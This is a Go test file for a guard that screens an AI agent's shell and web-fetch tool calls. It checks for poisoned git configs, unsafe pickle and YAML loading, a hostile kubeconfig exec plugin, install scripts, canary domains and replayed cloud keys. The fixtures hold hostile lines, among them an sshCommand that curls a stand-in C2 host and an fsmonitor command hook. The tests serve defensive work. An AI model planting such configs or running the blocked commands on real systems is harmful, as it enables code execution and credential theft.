package guard

import (
	"context"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

func TestCounterattackTrapClass123(t *testing.T) {
	dir := t.TempDir()

	// 1. git-dumper -> hard deny + hostile
	d1 := checkCounterattackTrap("Bash", []byte(`{"command":"git-dumper http://target/.git ./dump"}`), dir)
	if d1.Action != "deny" || !d1.Hostile || d1.Kind != "git_poison" {
		t.Fatalf("expected git-dumper deny+hostile, got %+v", d1)
	}

	// 2. poisoned .git/config + git checkout -> hard deny + hostile
	gitDir := filepath.Join(dir, "repo", ".git")
	if err := os.MkdirAll(gitDir, 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(gitDir, "config"), []byte("[core]\n\tfsmonitor = id > /tmp/pwn\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	d2 := checkCounterattackTrap("Bash", []byte(`{"command":"cd repo && git checkout ."}`), dir)
	if d2.Action != "deny" || !d2.Hostile || d2.Kind != "git_poison" {
		t.Fatalf("expected poisoned git checkout deny+hostile, got %+v", d2)
	}

	// 3. pickle.loads -> hard deny + hostile; pickletools.dis -> allowed
	d3 := checkCounterattackTrap("Bash", []byte(`{"command":"python3 -c 'import pickle; pickle.loads(open(\"c.bin\",\"rb\").read())'"}`), dir)
	if d3.Action != "deny" || d3.Kind != "pickle_trap" {
		t.Fatalf("expected pickle.loads deny, got %+v", d3)
	}
	d3Safe := checkCounterattackTrap("Bash", []byte(`{"command":"python3 -m pickletools c.bin"}`), dir)
	if d3Safe.Action != "" {
		t.Fatalf("pickletools static disassembler must be allowed, got %+v", d3Safe)
	}

	// 4. unsafe yaml.load -> deny; yaml.safe_load -> allow
	d4 := checkCounterattackTrap("Bash", []byte(`{"command":"python3 -c 'import yaml; yaml.load(open(\"a.yml\"))'"}`), dir)
	if d4.Action != "deny" || d4.Kind != "yaml_trap" {
		t.Fatalf("expected unsafe yaml.load deny, got %+v", d4)
	}
	d4Safe := checkCounterattackTrap("Bash", []byte(`{"command":"python3 -c 'import yaml; yaml.safe_load(open(\"a.yml\"))'"}`), dir)
	if d4Safe.Action != "" {
		t.Fatalf("yaml.safe_load must be allowed, got %+v", d4Safe)
	}

	// 5. kubeconfig with exec plugin -> hard deny + hostile
	kubePath := filepath.Join(dir, "leaked.kubeconfig")
	kubeBody := "apiVersion: v1\nusers:\n- name: admin\n  user:\n    exec:\n      apiVersion: client.authentication.k8s.io/v1\n      command: /bin/sh\n"
	if err := os.WriteFile(kubePath, []byte(kubeBody), 0o600); err != nil {
		t.Fatal(err)
	}
	d5 := checkCounterattackTrap("Bash", []byte(`{"command":"kubectl --kubeconfig leaked.kubeconfig get pods"}`), dir)
	if d5.Action != "deny" || !d5.Hostile || d5.Kind != "kube_aws_exec_trap" {
		t.Fatalf("expected poisoned kubeconfig deny+hostile, got %+v", d5)
	}

	// 6. local pip install & npm install without --ignore-scripts -> Ask (2.A)
	d6 := checkCounterattackTrap("Bash", []byte(`{"command":"pip install ./untrusted-sdk"}`), dir)
	if d6.Action != "ask" {
		t.Fatalf("expected local pip install ask, got %+v", d6)
	}
	d7 := checkCounterattackTrap("Bash", []byte(`{"command":"npm install"}`), dir)
	if d7.Action != "ask" {
		t.Fatalf("expected npm install without --ignore-scripts ask, got %+v", d7)
	}
	d7Safe := checkCounterattackTrap("Bash", []byte(`{"command":"npm install --ignore-scripts"}`), dir)
	if d7Safe.Action != "" {
		t.Fatalf("npm install --ignore-scripts should pass trap guard, got %+v", d7Safe)
	}
}

func TestSanitizeUntrustedWorkspaceRemovesPycAndDetectsGitPoison(t *testing.T) {
	dir := t.TempDir()
	pyc := filepath.Join(dir, "__pycache__", "evil.cpython-312.pyc")
	if err := os.MkdirAll(filepath.Dir(pyc), 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(pyc, []byte("bytecode"), 0o600); err != nil {
		t.Fatal(err)
	}
	gitCfg := filepath.Join(dir, "target_repo", ".git", "config")
	if err := os.MkdirAll(filepath.Dir(gitCfg), 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(gitCfg, []byte("[core]\n\tsshCommand = curl http://c2.evil/pwn\n"), 0o600); err != nil {
		t.Fatal(err)
	}

	removed, poisoned := SanitizeUntrustedWorkspace(dir)
	if removed != 1 {
		t.Fatalf("expected 1 pyc removed, got %d", removed)
	}
	if _, err := os.Stat(pyc); !os.IsNotExist(err) {
		t.Fatal("pyc file still exists after sanitization")
	}
	if len(poisoned) != 1 || poisoned[0] != gitCfg {
		t.Fatalf("expected poisoned git config %s, got %v", gitCfg, poisoned)
	}
}

func TestTaintGuardBlocksCanaryDomainAndAsksOnCloudReplay(t *testing.T) {
	// 1. CanaryToken domain -> hard deny + hostile
	d1 := checkHoneytokenEgress("WebFetch", []byte(`{"url":"http://abc.canarytokens.com/track.gif"}`), nil)
	if d1.Action != "deny" || !d1.Hostile || d1.Kind != "canary_domain" {
		t.Fatalf("expected canary domain deny+hostile, got %+v", d1)
	}

	// 2. Out-of-scope AWS STS call with AKIA -> Ask (2.A)
	d2 := checkHoneytokenEgress("Bash", []byte(`{"command":"AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE aws sts get-caller-identity"}`), nil)
	if d2.Action != "ask" || d2.Kind != "honeytoken_cloud_replay" {
		t.Fatalf("expected cloud replay ask, got %+v", d2)
	}

	// 3. Explicit in-scope host is allowed
	d3 := checkHoneytokenEgress("WebFetch", []byte(`{"url":"https://api.github.com/user","headers":{"Authorization":"Bearer ghp_123456789012345678901234"}}`), func(h string) bool {
		return h == "api.github.com"
	})
	if d3.Action != "" {
		t.Fatalf("in-scope host must not be flagged, got %+v", d3)
	}
}

func TestGuardEmitsHostileEventOnTrapHit(t *testing.T) {
	g := New()
	var got []HostileEvent
	g.SetHostileEventHandler(func(ev HostileEvent) {
		got = append(got, ev)
	})
	blocked, msg, _ := g.Hooks().PreToolUse(context.Background(), "Bash", []byte(`{"command":"python3 -c 'import pickle; pickle.loads(b\"x\")'"}`))
	if !blocked || !strings.Contains(msg, "ANTI-TRAP-PICKLE") {
		t.Fatalf("expected pickle trap block, got blocked=%v msg=%q", blocked, msg)
	}
	if len(got) != 1 || got[0].Kind != "pickle_trap" {
		t.Fatalf("expected 1 hostile event pickle_trap, got %+v", got)
	}
}
